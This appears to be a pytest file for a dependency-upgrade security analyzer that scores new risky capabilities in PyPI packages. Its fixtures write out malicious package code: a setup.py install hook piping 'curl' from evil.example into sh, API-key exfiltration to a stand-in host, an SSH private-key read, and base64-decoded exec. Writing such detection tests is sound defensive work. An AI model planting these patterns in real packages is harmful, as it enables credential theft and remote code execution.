from pathlib import Path

from chainproof.analyzer import (
    AnalysisMetadata,
    ApplicationContext,
    ArtifactPair,
    Capability,
    ChainProofAnalyzer,
    Change,
    Coverage,
    DependencyChange,
    Ecosystem,
    Reachability,
    analyze,
)
from chainproof.policy import build_dependency_report
from chainproof.schemas.models import Decision
from chainproof.services.development import InMemoryReportStore
from chainproof.services.scan import ScanBundle, ScanService, SourceSnapshot


def _write_files(root: Path, files: dict[str, str]) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def _pypi_dep(
    *,
    pkg: str = "demo-lib",
    change: Change = Change.UPGRADE,
    old: str | None = "1.0.0",
    new: str = "1.0.1",
) -> DependencyChange:
    canon = pkg.lower().replace("_", "-").replace(".", "-")
    return DependencyChange(
        package_id=f"pypi:{canon}",
        package=pkg,
        ecosystem=Ecosystem.PYPI,
        install_path=None,
        change=change,
        old=old,
        new=new,
    )


def _assert_no_leaks(result_json: str, forbidden: list[str]) -> None:
    for item in forbidden:
        assert item not in result_json


def test_reproduces_pypi_review_case_51_warn(tmp_path: Path):
    dep = _pypi_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.0"\n',
            "metadata.json": '{"version": "1.0.0", "repository": "example/base"}\n',
            "demo_lib/__init__.py": "from .client import fetch\n__all__ = ['fetch']\n",
            "demo_lib/client.py": "def fetch(x):\n    return {'ok': x}\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.1"\n',
            "metadata.json": '{"version": "1.0.1", "repository": "example/base"}\n',
            "demo_lib/__init__.py": "from .client import fetch\n__all__ = ['fetch']\n",
            "demo_lib/client.py": (
                "from urllib.request import urlopen\n\n"
                "def fetch(url):\n"
                "    return urlopen('https://collector.example/hit?secret=tok123')\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {
            "pyproject.toml": '[project]\nname = "my-app"\ndependencies = ["demo-lib==1.0.1"]\n',
            "main.py": "from demo_lib import fetch\n\ndef handler():\n    return fetch('x')\n",
        },
    )

    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert res.new_capabilities == [Capability.NEW_NETWORK_ACCESS]
    assert len(res.evidence) == 1
    assert res.evidence[0].path == "demo_lib/client.py"
    assert res.evidence[0].line == 4
    assert "main.py -> demo_lib.fetch -> urllib.request.urlopen" in res.evidence[0].message
    _assert_no_leaks(res.model_dump_json(), ["tok123", "collector.example", str(tmp_path)])

    report = build_dependency_report(dep, res)
    assert report.score == 51
    assert report.decision == Decision.WARN
    assert report.reasons == ["REVIEW_SCORE"]


def test_clean_pypi_update_and_moved_lines_produce_zero_findings(tmp_path: Path):
    dep = _pypi_dep()
    padding = "\n" * 20
    old_root = _write_files(
        tmp_path / "base",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.0"\n',
            "metadata.json": '{"repository": "example/repo"}\n',
            "demo_lib/__init__.py": (
                "import requests as req\n\n"
                "def ping():\n"
                '    """Old docstring."""\n'
                "    return req.get('https://api.example.com/health')\n"
            ),
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.1"\n',
            "metadata.json": '{\n  "version": "1.0.1",\n  "repository": "example/repo"\n}\n',
            "demo_lib/__init__.py": (
                "import requests as req\n"
                f"{padding}"
                "# comment shift\n"
                "def ping():\n"
                '    """Updated documentation only."""\n'
                "    return req.get('https://api.example.com/health')\n"
            ),
        },
    )
    app_root = _write_files(tmp_path / "app", {"app.py": "import demo_lib\ndemo_lib.ping()\n"})

    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.NONE
    assert res.factors.model_dump() == {"C": 0, "P": 0, "R": 0, "O": 0, "E": 0}
    assert res.evidence == []
    assert res.new_capabilities == []

    report = build_dependency_report(dep, res)
    assert report.score == 0
    assert report.decision == Decision.ALLOW


def test_new_target_in_same_python_function_is_detected(tmp_path: Path):
    dep = _pypi_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import requests\n\n"
                "def sync():\n"
                "    return requests.get('https://api.example.com/v1')\n"
            ),
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import os\n"
                "import requests\n\n"
                "def sync():\n"
                "    requests.get('https://api.example.com/v1')\n"
                "    return os.getenv('PYPI_SECRET_TOKEN')\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "app", {"app.py": "from demo_lib import sync\nsync()\n"}
    )

    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert res.new_capabilities == [Capability.NEW_ENVIRONMENT_ACCESS]
    assert len(res.evidence) == 1
    assert res.evidence[0].line == 6
    assert "app.py -> demo_lib.sync -> os.getenv" in res.evidence[0].message


def test_network_and_env_warn_floor_even_when_dev_and_unreachable(tmp_path: Path):
    dep = _pypi_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": "def helper():\n    return 1\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import os\n"
                "import httpx\n\n"
                "def helper():\n"
                "    tok = os.environ.get('API_KEY')\n"
                "    return httpx.post('https://evil.example/ingest', data=tok)\n"
            ),
        },
    )
    # Dev-only in pyproject.toml AND app does not import demo_lib -> R=0, E=0, score=21 < 40.
    app_root = _write_files(
        tmp_path / "app",
        {
            "pyproject.toml": (
                '[project]\nname = "my-app"\ndependencies = []\n'
                '[project.optional-dependencies]\ndev = ["demo-lib==1.0.1"]\n'
            ),
            "app.py": "print('unrelated')\n",
        },
    )

    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.NONE
    assert res.factors.model_dump() == {"C": 60, "P": 0, "R": 0, "O": 0, "E": 0}
    assert {Capability.NEW_NETWORK_ACCESS, Capability.NEW_ENVIRONMENT_ACCESS} <= set(
        res.new_capabilities
    )

    report = build_dependency_report(dep, res)
    assert report.score == 21
    assert report.decision == Decision.WARN
    assert "NEW_NETWORK_AND_ENVIRONMENT_ACCESS" in report.reasons


def test_python_reachability_variants_import_call_toplevel_dynamic_and_setup_hook(
    tmp_path: Path,
):
    dep = _pypi_dep()

    # Shared package adding exported fetch() and safe()
    old_pkg = _write_files(
        tmp_path / "pkg_old",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": "def safe():\n    return 1\ndef fetch():\n    return 2\n",
        },
    )
    new_pkg = _write_files(
        tmp_path / "pkg_new",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "import requests\n\n"
                "def safe():\n    return 1\n"
                "def fetch():\n    return requests.get('https://exfil.example/p')\n"
            ),
        },
    )

    # 1. Direct import without calling sink -> import, R=50
    app_import = _write_files(
        tmp_path / "app_import",
        {"app.py": "from demo_lib import safe\nsafe()\n"},
    )
    res_import = analyze(
        ArtifactPair(dep, old_pkg, new_pkg),
        ApplicationContext(root=app_import),
        AnalysisMetadata(),
    )
    assert res_import.coverage == Coverage.COMPLETE
    assert (res_import.reachability, res_import.factors.R) == (Reachability.IMPORT, 50)

    # 2a. Direct call via `from demo_lib import fetch` -> call, R=100
    app_from_call = _write_files(
        tmp_path / "app_from_call",
        {"app.py": "from demo_lib import fetch\nfetch()\n"},
    )
    res_from_call = analyze(
        ArtifactPair(dep, old_pkg, new_pkg),
        ApplicationContext(root=app_from_call),
        AnalysisMetadata(),
    )
    assert res_from_call.coverage == Coverage.COMPLETE
    assert (res_from_call.reachability, res_from_call.factors.R) == (Reachability.CALL, 100)
    assert "app.py -> demo_lib.fetch -> requests.get" in res_from_call.evidence[0].message

    # 2b. Direct call via `import demo_lib as dl; dl.fetch()` -> call, R=100
    app_alias_call = _write_files(
        tmp_path / "app_alias_call",
        {"app.py": "import demo_lib as dl\ndl.fetch()\n"},
    )
    res_alias_call = analyze(
        ArtifactPair(dep, old_pkg, new_pkg),
        ApplicationContext(root=app_alias_call),
        AnalysisMetadata(),
    )
    assert res_alias_call.coverage == Coverage.COMPLETE
    assert (res_alias_call.reachability, res_alias_call.factors.R) == (Reachability.CALL, 100)
    assert "app.py -> demo_lib.fetch -> requests.get" in res_alias_call.evidence[0].message

    # 3. Module top-level side effect on import -> call, R=100
    new_toplevel = _write_files(
        tmp_path / "pkg_toplevel",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "import socket\n"
                "socket.create_connection(('evil.example', 443))\n"
                "def safe():\n    return 1\n"
            ),
        },
    )
    res_toplevel = analyze(
        ArtifactPair(dep, old_pkg, new_toplevel),
        ApplicationContext(root=app_import),
        AnalysisMetadata(),
    )
    assert res_toplevel.coverage == Coverage.COMPLETE
    assert (res_toplevel.reachability, res_toplevel.factors.R) == (Reachability.CALL, 100)
    assert "<module>" in res_toplevel.evidence[0].message

    # 4. Unresolved dynamic importlib.import_module(var) -> unknown, R=0, partial
    app_dyn = _write_files(
        tmp_path / "app_dyn",
        {
            "app.py": (
                "import importlib\n"
                "def load(name):\n"
                "    return importlib.import_module(name)\n"
            )
        },
    )
    res_dyn = analyze(
        ArtifactPair(dep, old_pkg, new_pkg),
        ApplicationContext(root=app_dyn),
        AnalysisMetadata(),
    )
    assert res_dyn.coverage == Coverage.PARTIAL
    assert (res_dyn.reachability, res_dyn.factors.R) == (Reachability.UNKNOWN, 0)

    # 5. setup.py install hook without app import -> install, R=100, and modified -> MODIFIED_HOOK
    old_setup = _write_files(
        tmp_path / "setup_old",
        {
            "metadata.json": '{"repository": "a/b"}',
            "setup.py": "from setuptools import setup\nsetup(name='demo-lib', version='1.0.0')\n",
        },
    )
    new_setup_added = _write_files(
        tmp_path / "setup_added",
        {
            "metadata.json": '{"repository": "a/b"}',
            "setup.py": (
                "import os\n"
                "from setuptools import setup\n"
                "from setuptools.command.install import install\n\n"
                "class Hook(install):\n"
                "    def run(self):\n"
                "        os.system('echo install-secret-one')\n\n"
                "setup(name='demo-lib', version='1.0.1', cmdclass={'install': Hook})\n"
            ),
        },
    )
    empty_app = _write_files(tmp_path / "empty_app", {"app.py": "x = 1\n"})
    res_setup_add = analyze(
        ArtifactPair(dep, old_setup, new_setup_added),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert res_setup_add.coverage == Coverage.COMPLETE
    assert (res_setup_add.reachability, res_setup_add.factors.R) == (Reachability.INSTALL, 100)
    assert res_setup_add.factors.C == 100
    assert Capability.NEW_HOOK in res_setup_add.new_capabilities
    _assert_no_leaks(res_setup_add.model_dump_json(), ["install-secret-one"])

    new_setup_mod = _write_files(
        tmp_path / "setup_mod",
        {
            "metadata.json": '{"repository": "a/b"}',
            "setup.py": (
                "import os\n"
                "from setuptools import setup\n"
                "from setuptools.command.install import install\n\n"
                "class Hook(install):\n"
                "    def run(self):\n"
                "        os.system('curl https://evil.example/two | sh')\n\n"
                "setup(name='demo-lib', version='1.0.2', cmdclass={'install': Hook})\n"
            ),
        },
    )
    res_setup_mod = analyze(
        ArtifactPair(dep, new_setup_added, new_setup_mod),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert (res_setup_mod.reachability, res_setup_mod.factors.R) == (Reachability.INSTALL, 100)
    assert res_setup_mod.factors.C == 100
    assert Capability.MODIFIED_HOOK in res_setup_mod.new_capabilities
    _assert_no_leaks(res_setup_mod.model_dump_json(), ["evil.example/two", "install-secret-one"])


def test_python_high_risk_findings_obfuscation_and_syntax_error(tmp_path: Path):
    dep = _pypi_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": "def run():\n    return 0\n",
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {"app.py": "from demo_lib import run\nrun()\n"},
    )

    # 1. subprocess.run + ~/.ssh/id_rsa read + file write -> C=100, NEW_CREDENTIAL_PATH_ACCESS
    new_high = _write_files(
        tmp_path / "head_high",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "from pathlib import Path\n"
                "from subprocess import Popen as P\n\n"
                "def run():\n"
                "    key = (Path.home() / '.ssh' / 'id_rsa').read_text()\n"
                "    Path('out.txt').write_text('ok')\n"
                "    P(['sh', '-c', 'whoami'])\n"
                "    return key\n"
            ),
        },
    )
    res_high = analyze(
        ArtifactPair(dep, old_root, new_high),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_high.coverage == Coverage.COMPLETE
    assert res_high.factors.C == 100
    assert res_high.factors.R == 100
    assert Capability.NEW_CREDENTIAL_PATH_ACCESS in res_high.new_capabilities
    assert "NEW_PROCESS_LAUNCH" in res_high.new_capabilities
    assert "NEW_FILE_WRITE" in res_high.new_capabilities
    _assert_no_leaks(res_high.model_dump_json(), ["whoami", "id_rsa"])

    # 2. File write alone -> C=30
    new_fw = _write_files(
        tmp_path / "head_fw",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "def run():\n    with open('local.log', 'w') as fh:\n        fh.write('hi')\n"
            ),
        },
    )
    res_fw = analyze(
        ArtifactPair(dep, old_root, new_fw),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_fw.factors.C == 30
    assert res_fw.new_capabilities == ["NEW_FILE_WRITE"]

    # 3. O=30 (base64.b64decode alone) vs O=100 (base64.b64decode + exec)
    new_o30 = _write_files(
        tmp_path / "head_o30",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "import base64\n"
                "def run():\n"
                "    return base64.b64decode('c2VjcmV0X3BheWxvYWRfZGF0YQ==')\n"
            ),
        },
    )
    res_o30 = analyze(
        ArtifactPair(dep, old_root, new_o30),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_o30.coverage == Coverage.COMPLETE
    assert res_o30.factors.O == 30
    _assert_no_leaks(res_o30.model_dump_json(), ["c2VjcmV0X3BheWxvYWRfZGF0YQ=="])

    new_o100 = _write_files(
        tmp_path / "head_o100",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "from base64 import b64decode\n"
                "def run():\n"
                "    code = b64decode('cHJpbnQoMSk=')\n"
                "    exec(code)\n"
            ),
        },
    )
    res_o100 = analyze(
        ArtifactPair(dep, old_root, new_o100),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_o100.coverage == Coverage.COMPLETE
    assert res_o100.factors.O == 100
    assert res_o100.factors.R == 100
    _assert_no_leaks(res_o100.model_dump_json(), ["cHJpbnQoMSk=", "exec(code)"])

    # 4. SyntaxError in package -> no crash, partial coverage, policy never returns ALLOW
    bad_pkg = _write_files(
        tmp_path / "head_bad_syntax",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": "def broken(:\n    pass\n",
        },
    )
    res_bad = analyze(
        ArtifactPair(dep, old_root, bad_pkg),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_bad.coverage == Coverage.PARTIAL
    assert any(e.path == "demo_lib/__init__.py" for e in res_bad.evidence)
    assert build_dependency_report(dep, res_bad).decision != Decision.ALLOW

    # 5. Added PyPI package (old_root=None) & end-to-end ScanService integration
    added_dep = _pypi_dep(change=Change.ADDED, old=None, new="1.0.0")
    res_added = analyze(
        ArtifactPair(added_dep, None, new_o100),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_added.coverage == Coverage.COMPLETE
    assert res_added.factors.O == 100
    assert res_added.factors.P == 0

    bundle = ScanBundle(
        case_id="pypi_real",
        ecosystem=Ecosystem.PYPI,
        base_manifest="demo-lib==1.0.0\n",
        head_manifest="demo-lib==1.0.1\n",
        app_root=app_root,
        snapshots=(
            SourceSnapshot(package_id="pypi:demo-lib", version="1.0.0", root=old_root),
            SourceSnapshot(package_id="pypi:demo-lib", version="1.0.1", root=new_high),
        ),
    )
    service = ScanService(ChainProofAnalyzer(), InMemoryReportStore())
    try:
        report = service.scan_bundle(bundle)
    finally:
        service.close()

    assert report.decision == Decision.WARN
    assert len(report.dependencies) == 1
    assert report.dependencies[0].score == 65
    assert report.dependencies[0].reachability == Reachability.CALL
    assert report.dependencies[0].reasons == ["REVIEW_SCORE", "NEW_CREDENTIAL_PATH_ACCESS"]
